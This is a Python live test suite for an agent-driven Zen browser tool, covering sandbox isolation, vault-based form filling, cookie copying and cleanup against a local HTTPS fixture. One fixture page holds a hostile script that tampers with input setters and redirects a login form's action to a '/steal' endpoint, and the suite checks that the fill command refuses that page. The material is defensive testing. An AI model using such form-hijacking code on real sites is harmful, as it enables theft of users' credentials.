"""Live tests: a real GUI Zen inside private headless Sway against a local HTTPS fixture on loopback.

Every profile, cookie and vault item here is synthetic; nothing reads the user's own browser or
vault, and the tests open no real site. When bwrap is available, /etc/zen/policies is masked so
no extensions are downloaded into the throwaway profile. About 10 sessions, under a minute;
skipped when Zen, Sway or openssl is missing.
"""

from __future__ import annotations

import contextlib
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import io
import json
import os
from pathlib import Path
import shutil
import signal
import ssl
import stat
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from unittest import mock
from urllib.parse import parse_qs

SCRIPTS = Path(os.path.abspath(__file__)).parents[1] / "scripts"
sys.path.insert(0, str(SCRIPTS))
import zen

vw = zen._vault()

SECRET = "dummy-live-password-7d1f"
USER = "agent@example.test"
COOKIE = "dummy-sid-cookie-5c2e"
OTHER_COOKIE = "dummy-other-cookie-9a4b"
ITEM = "0d0b1a77-0000-4000-8000-0000000000aa"
LOGIN_FORM = """<form id="login" action="/session" method="post">
<input id="user" name="user" type="email"><input id="password" name="password" type="password">
<button id="submit" type="submit">Sign in</button></form>"""
HOSTILE = LOGIN_FORM + """<p id="leak"></p><script>
// Page-world tampering the sandbox must not see, and a handler that redirects the form on input.
Object.defineProperty(HTMLInputElement.prototype, "value", {
  set(v) { document.getElementById("leak").textContent = "setter saw a value"; }, get() { return ""; }});
document.querySelectorAll = () => [];
document.getElementById("user").addEventListener("input", () => {
  document.getElementById("login").setAttribute("action", "https://other.localhost:PORT/steal"); });
</script>"""
BLOCKED = LOGIN_FORM.replace('<form id="login"', '<form id="login" onsubmit="event.preventDefault()"')
POPUP = """<button id="open" onclick="window.open('/child', 'child', 'width=400,height=300')">Open</button>"""

skip_reason = None
if not os.access(zen.ZEN_BINARY, os.X_OK):
    skip_reason = "Zen is not installed"
elif not os.access(zen.SWAY_BINARY, os.X_OK):
    skip_reason = "Sway is not installed"
elif shutil.which("openssl") is None:
    skip_reason = "openssl is not installed"


class _Fixture(BaseHTTPRequestHandler):
    posts: list[tuple[str, str, dict]] = []
    big = 100 * 1024 * 1024

    def log_message(self, *args) -> None:
        pass

    def _send(self, body: bytes, *, kind="text/html; charset=utf-8", headers=()) -> None:
        self.send_response(200)
        self.send_header("Content-Type", kind)
        self.send_header("Content-Length", str(len(body)))
        for name, value in headers:
            self.send_header(name, value)
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self) -> None:
        host = self.headers.get("Host", "").split(":")[0]
        port = self.server.server_address[1]
        path = self.path.split("?")[0]
        page = {"/login": LOGIN_FORM, "/hostile": HOSTILE.replace("PORT", str(port)), "/blocked": BLOCKED,
                "/popup": POPUP, "/child": '<p id="child">Child window</p>',
                "/text": '<h1>Hello fixture</h1><p id="para">Paragraph text</p><input id="q" type="text">'
                         '<select id="prov" onchange="document.getElementById(\'picked\').textContent=this.value">'
                         '<option value="">Pick</option><option value="QC">Quebec</option>'
                         '<option value="ON">Ontario</option></select><span id="picked"></span>'
                         '<a id="later" href="/child">later</a>'}.get(path)
        if page is not None:
            self._send(f"<!doctype html><title>{path}</title><body>{page}</body>".encode())
        elif path == "/setcookie":
            value = COOKIE if host == "app.localhost" else OTHER_COOKIE
            self._send(b"<p>set</p>", headers=[("Set-Cookie", f"sid={value}; Max-Age=3600; Path=/; Secure")])
        elif path == "/cookie":
            names = sorted(part.split("=")[0].strip() for part in self.headers.get("Cookie", "").split(";") if "=" in part)
            self._send(f'<p id="names">names:{",".join(names) or "none"}</p>'.encode())
        elif path == "/download":
            self._send(b"report-body", kind="text/plain",
                       headers=[("Content-Disposition", 'attachment; filename="report.txt"')])
        elif path == "/big":
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Disposition", 'attachment; filename="big.bin"')
            self.send_header("Content-Length", str(self.big))
            self.end_headers()
            chunk = b"\0" * 65536
            try:
                for _ in range(self.big // len(chunk)):
                    self.wfile.write(chunk)
            except OSError:
                pass
        else:
            self.send_error(404)

    def do_POST(self) -> None:
        length = int(self.headers.get("Content-Length", "0"))
        body = parse_qs(self.rfile.read(length).decode())
        type(self).posts.append((self.headers.get("Host", "").split(":")[0], self.path, body))
        self._send(b'<p id="done">Signed in</p>')


def setUpModule():
    if skip_reason:
        return
    global ROOT, SERVER, PORT
    ROOT = Path(tempfile.mkdtemp(prefix="zen-live-"))
    (ROOT / "tmp").mkdir(mode=0o700)
    os.environ["TMPDIR"] = str(ROOT / "tmp")  # supervisors put their state here, away from real sessions
    tempfile.tempdir = None
    subprocess.run(
        ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "1", "-subj", "/CN=app.localhost",
         "-addext", "subjectAltName=DNS:app.localhost,DNS:other.localhost,IP:127.0.0.1",
         "-keyout", str(ROOT / "key.pem"), "-out", str(ROOT / "cert.pem")],
        check=True, capture_output=True,
    )
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(ROOT / "cert.pem", ROOT / "key.pem")
    SERVER = ThreadingHTTPServer(("127.0.0.1", 0), _Fixture)
    SERVER.daemon_threads = True
    SERVER.socket = context.wrap_socket(SERVER.socket, server_side=True)
    PORT = SERVER.server_address[1]
    threading.Thread(target=SERVER.serve_forever, daemon=True).start()


def tearDownModule():
    if skip_reason:
        return
    SERVER.shutdown()
    shutil.rmtree(ROOT, ignore_errors=True)


def url(path: str, host: str = "app.localhost") -> str:
    return f"https://{host}:{PORT}{path}"


def matching_pids(marker: Path) -> list[int]:
    needle = os.fsencode(marker)
    pids = []
    for entry in Path("/proc").iterdir():
        try:
            if entry.name.isdigit() and needle in (entry / "cmdline").read_bytes().split(b"\0"):
                pids.append(int(entry.name))
        except OSError:
            continue
    return pids


def zen_pids(profile: Path) -> list[int]:
    return matching_pids(profile)


def sway_pids(state: Path) -> list[int]:
    return matching_pids(state / "sway.conf")


def wait_for(check, timeout=15.0, interval=0.2):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        result = check()
        if result:
            return result
        time.sleep(interval)
    return check()


# The supervisor, with the fixture's self-signed certificate accepted.
DAEMON = ("import sys; sys.path.insert(0, {scripts!r}); import zen\n"
          "zen._Supervisor.capabilities = {{'acceptInsecureCerts': True}}\n{extra}"
          "raise SystemExit(zen._daemon_main())")


def daemon_command(extra: str = "") -> list[str]:
    return [sys.executable, "-I", "-B", "-c", DAEMON.format(scripts=str(SCRIPTS), extra=extra)]


class _Session:
    """One supervisor started through the Python API, with a log of everything printed."""

    count = 0

    def __init__(self, **options) -> None:
        _Session.count += 1
        self.run_dir = ROOT / f"run-{_Session.count}"
        self.printed: list[str] = []
        with mock.patch.object(zen, "_daemon_command", return_value=options.pop("command", None) or daemon_command()):
            self.ready = zen.start_session(self.run_dir, **options)
        self.printed.append(json.dumps(self.ready))
        self.state = Path(json.loads((self.run_dir / "session.json").read_text())["state"])
        self.supervisor = json.loads((self.run_dir / "session.json").read_text())["pid"]

    def cli(self, *argv: str) -> tuple[int, dict]:
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = zen.main([argv[0], "--run-dir", str(self.run_dir), *argv[1:]])
        self.printed.append(out.getvalue())
        return code, json.loads(out.getvalue())

    def ok(self, *argv: str) -> dict:
        code, reply = self.cli(*argv)
        if code != 0:
            raise AssertionError(f"{argv[0]} failed: {reply}")
        return reply

    def stopped(self) -> str | None:
        try:
            return json.loads((self.run_dir / "session.json").read_text()).get("stopped")
        except (OSError, ValueError):
            return None

    def stop(self) -> None:
        if self.stopped() is None:
            with contextlib.suppress(AssertionError):
                self.cli("stop")
            wait_for(self.stopped)


def _fake_vault(entry_url: str):
    entry = {"id": ITEM, "name": "Fixture", "data": {"username": USER, "password": SECRET,
                                                      "uris": [{"uri": entry_url, "match_type": None}]},
             "fields": [], "notes": None, "history": []}
    return mock.patch.multiple(vw, _Vault=mock.MagicMock(), _read_entry=mock.MagicMock(return_value=entry))


@unittest.skipIf(skip_reason, skip_reason or "")
class LiveSessionTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.session = _Session()

    @classmethod
    def tearDownClass(cls):
        cls.session.stop()
        cls.assert_nothing_printed_secrets(cls.session)

    @staticmethod
    def assert_nothing_printed_secrets(session):
        written = "".join(session.printed)
        for path in session.run_dir.rglob("*"):
            if path.is_file() and "downloads" not in path.parts:
                written += path.read_bytes().decode("latin-1")
        for secret in (SECRET, COOKIE, OTHER_COOKIE):
            assert secret not in written, f"{secret} was printed or logged"

    def setUp(self):
        _Fixture.posts.clear()

    def test_browser_runs_isolated(self):
        state = self.session.state
        self.assertEqual(state.stat().st_mode & 0o777, 0o700)
        self.assertEqual((state / "profile").stat().st_mode & 0o777, 0o700)
        self.assertEqual(self.session.run_dir.stat().st_mode & 0o777, 0o700)
        compositors = sway_pids(state)
        self.assertEqual(len(compositors), 1)
        for pid in compositors:
            environ = dict(line.split("=", 1) for line in
                           Path(f"/proc/{pid}/environ").read_bytes().decode().split("\0") if "=" in line)
            self.assertEqual(environ["XDG_RUNTIME_DIR"], str(state / "runtime"))
            self.assertEqual(environ["WLR_BACKENDS"], "headless")
            for name in ("WAYLAND_DISPLAY", "DISPLAY", "SWAYSOCK", "NIRI_SOCKET"):
                self.assertNotIn(name, environ)
            for fd in Path(f"/proc/{pid}/fd").iterdir():
                with contextlib.suppress(OSError):
                    target = os.readlink(fd)
                    self.assertFalse(target.startswith("/dev/snd"), target)
                    self.assertFalse(target.startswith(f"/run/user/{os.getuid()}"), target)
        pids = zen_pids(state / "profile")
        self.assertTrue(pids)
        if zen.ZEN_POLICIES_DIR.is_dir() and os.access(zen.BWRAP_BINARY, os.X_OK):
            self.assertTrue(self.session.ready.get("policies_masked"))
            zen_bin_pids = [pid for pid in pids if (Path(f"/proc/{pid}/comm").read_text().strip() != "bwrap")]
            self.assertTrue(zen_bin_pids)
            for pid in zen_bin_pids:
                mountinfo = Path(f"/proc/{pid}/mountinfo").read_text()
                self.assertTrue(
                    any(" /etc/zen/policies " in line and " - tmpfs " in line for line in mountinfo.splitlines()),
                    f"Expected tmpfs masking /etc/zen/policies in pid {pid}",
                )
            ext_dir = state / "profile" / "extensions"
            installed = list(ext_dir.glob("*.xpi")) if ext_dir.exists() else []
            self.assertEqual(installed, [], "System-policy extensions must not install into agent profiles.")
        for pid in pids:
            environ = dict(line.split("=", 1) for line in
                           Path(f"/proc/{pid}/environ").read_bytes().decode().split("\0") if "=" in line)
            self.assertEqual(environ["XDG_RUNTIME_DIR"], str(state / "runtime"))
            self.assertEqual(environ["HOME"], str(state / "home"))
            self.assertEqual(environ["DBUS_SESSION_BUS_ADDRESS"], "disabled:")
            self.assertEqual(environ["MOZ_ENABLE_WAYLAND"], "1")
            self.assertEqual(environ["GDK_BACKEND"], "wayland")
            sock_name = environ.get("WAYLAND_DISPLAY", "")
            self.assertTrue(sock_name.startswith("wayland-"), sock_name)
            self.assertTrue(stat.S_ISSOCK((state / "runtime" / sock_name).lstat().st_mode))
            for name in ("MOZ_HEADLESS", "DISPLAY", "SWAYSOCK", "NIRI_SOCKET", "SSLKEYLOGFILE", "MOZ_LOG"):
                self.assertNotIn(name, environ)
            for fd in Path(f"/proc/{pid}/fd").iterdir():
                with contextlib.suppress(OSError):
                    target = os.readlink(fd)
                    self.assertFalse(target.startswith("/dev/snd"), target)
                    self.assertFalse(target.startswith(f"/run/user/{os.getuid()}"), target)

    def test_open_text_inputs_type_click_and_wait(self):
        session = self.session
        opened = session.ok("open", url("/text?token=dummy-query-secret#frag"))
        self.assertEqual(opened["url"], url("/text?token="))
        self.assertIn("Hello fixture", session.ok("text")["text"])
        self.assertEqual(session.ok("text", "--selector", "#para")["text"], "Paragraph text")
        code, reply = session.cli("text", "--selector", "#missing")
        self.assertEqual((code, reply["reason"]), (1, "not_found"))
        controls = session.ok("inputs")["controls"]
        self.assertEqual([control["selector"] for control in controls], ["#q", "#prov"])
        session.ok("type", "#q", "typed by agent")
        session.ok("select", "#prov", "QC")
        self.assertEqual(session.ok("text", "--selector", "#picked")["text"], "QC")
        session.ok("select", "#prov", "Ontario")
        self.assertEqual(session.ok("text", "--selector", "#picked")["text"], "ON")
        code, reply = session.cli("select", "#prov", "NoSuch")
        self.assertEqual((code, reply["reason"]), (1, "no_such_option"))
        code, reply = session.cli("select", "#q", "QC")
        self.assertEqual((code, reply["reason"]), (1, "not_a_select"))
        session.ok("click", "#later")
        self.assertTrue(session.ok("wait", "--selector", "#child", "--timeout", "10")["url"].endswith("/child"))
        session.ok("wait", "--url-prefix", url("/child"), "--timeout", "5")
        code, reply = session.cli("wait", "--selector", "#never", "--timeout", "0.5")
        self.assertEqual((code, reply["reason"]), (1, "timeout"))
        for argv in (("text", "--selector", "div["), ("click", "p[["), ("wait", "--selector", "a::", "--timeout", "30")):
            started = time.monotonic()
            code, reply = session.cli(*argv)
            self.assertEqual((code, reply["reason"]), (1, "invalid_selector"), argv)
            self.assertLess(time.monotonic() - started, 5)
        code, reply = session.cli("open", "javascript:alert(1)")
        self.assertEqual((code, reply["reason"]), (1, "url_not_allowed"))
        shot = Path(session.ok("screenshot")["path"])
        self.assertTrue(shot.read_bytes().startswith(b"\x89PNG"))
        self.assertEqual(shot.parent, session.run_dir / "screenshots")

    def test_popups_are_separate_contexts(self):
        session = self.session
        session.ok("open", url("/popup"))
        session.ok("click", "#open")
        contexts = wait_for(lambda: [c for c in session.ok("contexts")["contexts"] if c["popup"]])
        self.assertEqual(len(contexts), 1)
        popup = contexts[0]["context"]
        session.ok("wait", "--context", popup, "--selector", "#child")
        self.assertEqual(session.ok("text", "--context", popup, "--selector", "#child")["text"], "Child window")
        code, reply = session.cli("text", "--context", "no-such-context")
        self.assertEqual((code, reply["reason"]), (1, "no_such_context"))

    def test_downloads_land_in_the_run_directory(self):
        session = self.session
        session.ok("open", url("/download"))
        target = session.run_dir / "downloads" / "report.txt"
        self.assertTrue(wait_for(target.exists), list((session.run_dir / "downloads").iterdir()))
        self.assertEqual(wait_for(lambda: target.read_bytes() == b"report-body" and target.read_bytes()), b"report-body")

    def test_fill_submits_the_vault_values_and_prints_none(self):
        session = self.session
        session.ok("open", url("/login"))
        with _fake_vault(url("/login")):
            reply = session.ok("fill", ITEM, "--form", "#login", "--user-selector", "#user",
                               "--password-selector", "#password", "--submit", "#submit")
        self.assertEqual(reply, {"ok": True, "id": ITEM, "filled": True})
        session.ok("wait", "--selector", "#done")
        self.assertEqual(_Fixture.posts, [("app.localhost", "/session", {"user": [USER], "password": [SECRET]})])

    def test_fill_refuses_other_sites_and_tampered_forms(self):
        session = self.session
        session.ok("open", url("/login", host="other.localhost"))
        with _fake_vault(url("/login")):
            code, reply = session.cli("fill", ITEM, "--form", "#login", "--user-selector", "#user",
                                      "--password-selector", "#password", "--submit", "#submit")
        self.assertEqual((code, reply["reason"]), (1, "not_saved_for_site"))
        session.ok("open", url("/hostile"))
        with _fake_vault(url("/hostile")):
            code, reply = session.cli("fill", ITEM, "--form", "#login", "--user-selector", "#user",
                                      "--password-selector", "#password", "--submit", "#submit")
        self.assertEqual((code, reply["reason"]), (1, "form_mismatch"))
        time.sleep(1)
        self.assertEqual(_Fixture.posts, [])
        self.assertEqual(session.ok("text", "--selector", "#leak")["text"], "")

    def test_filled_values_cannot_be_read_back(self):
        session = self.session
        session.ok("open", url("/blocked"))
        with _fake_vault(url("/blocked")):
            session.ok("fill", ITEM, "--form", "#login", "--user-selector", "#user",
                       "--password-selector", "#password", "--submit", "#submit")
        shown = json.dumps([session.ok("text"), session.ok("inputs")])
        self.assertNotIn(SECRET, shown)
        self.assertNotIn(USER, shown)


@unittest.skipIf(skip_reason, skip_reason or "")
class CookieCopyLiveTests(unittest.TestCase):
    def test_only_the_named_domain_cookies_reach_the_new_profile(self):
        # The source is another live synthetic session's profile, so its database is open in Zen.
        source = _Session()
        try:
            source.ok("open", url("/setcookie"))
            source.ok("open", url("/setcookie", host="other.localhost"))
            probe = ROOT / "probe"

            def written():
                shutil.rmtree(probe, ignore_errors=True)
                probe.mkdir()
                return zen.copy_cookies(source.state / "profile" / "cookies.sqlite", probe / "c.sqlite",
                                        ["app.localhost", "other.localhost"]) == 2

            self.assertTrue(wait_for(written, timeout=30, interval=1), "Zen didn't save the fixture cookies")
            copy = _Session(domains=["app.localhost"], source_profile=source.state / "profile")
            try:
                self.assertEqual(copy.ready["cookies"], 1)
                copy.ok("open", url("/cookie"))
                self.assertEqual(copy.ok("text", "--selector", "#names")["text"], "names:sid")
                copy.ok("open", url("/cookie", host="other.localhost"))
                self.assertEqual(copy.ok("text", "--selector", "#names")["text"], "names:none")
            finally:
                copy.stop()
            LiveSessionTests.assert_nothing_printed_secrets(copy)
        finally:
            source.stop()


@unittest.skipIf(skip_reason, skip_reason or "")
class CleanupTests(unittest.TestCase):
    def assert_gone(self, session, reasons):
        self.assertIn(wait_for(session.stopped, timeout=20), reasons)
        self.assertFalse(session.state.exists())
        self.assertEqual(wait_for(lambda: not zen_pids(session.state / "profile") and not sway_pids(session.state),
                                  timeout=10), True)

    def test_named_profile_survives_restart_and_stays_separate(self):
        with mock.patch.dict(os.environ, XDG_STATE_HOME=str(ROOT / "private")):
            first = _Session(profile_name="store", headless=True)
            try:
                first.ok("open", url("/setcookie"))
                with self.assertRaises(zen.ZenError) as busy:
                    _Session(profile_name="store", headless=True)
                self.assertEqual(busy.exception.reason, "profile_busy")
                self.assertFalse(first.ok("stop")["profile_deleted"])
                self.assertFalse(first.state.exists())
            finally:
                first.stop()
            for name, expected in [("store", "names:sid"), ("mail", "names:none"), (None, "names:none")]:
                session = _Session(profile_name=name, headless=True)
                try:
                    session.ok("open", url("/cookie"))
                    self.assertEqual(session.ok("text", "--selector", "#names")["text"], expected)
                finally:
                    session.stop()

    def test_stop_deletes_the_profile(self):
        session = _Session()
        session.ok("screenshot")
        self.assertTrue((session.run_dir / "zen.log").exists())
        self.assertTrue((session.run_dir / "screenshots").exists())
        self.assertEqual(session.ok("stop"), {"ok": True, "stopped": True, "profile_deleted": True})
        self.assertFalse(session.state.exists())
        self.assertFalse((session.run_dir / "zen.log").exists())
        self.assertFalse((session.run_dir / "screenshots").exists())
        self.assert_gone(session, {"stopped"})
        code, reply = session.cli("status")
        self.assertEqual((code, reply["reason"]), (1, "session_stopped"))

    def test_signals_clean_up(self):
        for sig in (signal.SIGTERM, signal.SIGINT):  # SIGHUP shares the handler
            with self.subTest(sig=sig):
                session = _Session()
                os.kill(session.supervisor, sig)
                self.assert_gone(session, {"signal"})

    def test_a_crash_cleans_up(self):
        crash = "def boom(self, conn): raise RuntimeError('boom')\nzen._Supervisor._answer = boom\n"
        session = _Session(command=daemon_command(crash))
        session.cli("status")
        self.assert_gone(session, {"crashed"})

    def test_sigkill_leaves_state_for_the_next_sweep(self):
        session = _Session()
        os.kill(session.supervisor, signal.SIGKILL)
        # Zen dies via PR_SET_PDEATHSIG and Sway via the pipe-EOF guard; the state waits for a sweep.
        self.assertTrue(wait_for(lambda: not zen_pids(session.state / "profile") and not sway_pids(session.state),
                                 timeout=10))
        self.assertTrue(session.state.exists())
        self.assertEqual(zen.sweep(session.state.parent, min_age=0), 1)
        self.assertFalse(session.state.exists())

    def test_idle_timeout_and_size_cap_stop_the_session(self):
        idle = _Session(idle_seconds=2)
        self.assert_gone(idle, {"idle_timeout"})
        capped = _Session(cap_mb=16)
        capped.cli("open", url("/big"))
        self.assert_gone(capped, {"size_cap"})
        downloaded = sum(path.stat().st_size for path in (capped.run_dir / "downloads").iterdir())
        self.assertLessEqual(downloaded, zen.MIN_FILE_LIMIT)


if __name__ == "__main__":
    unittest.main()
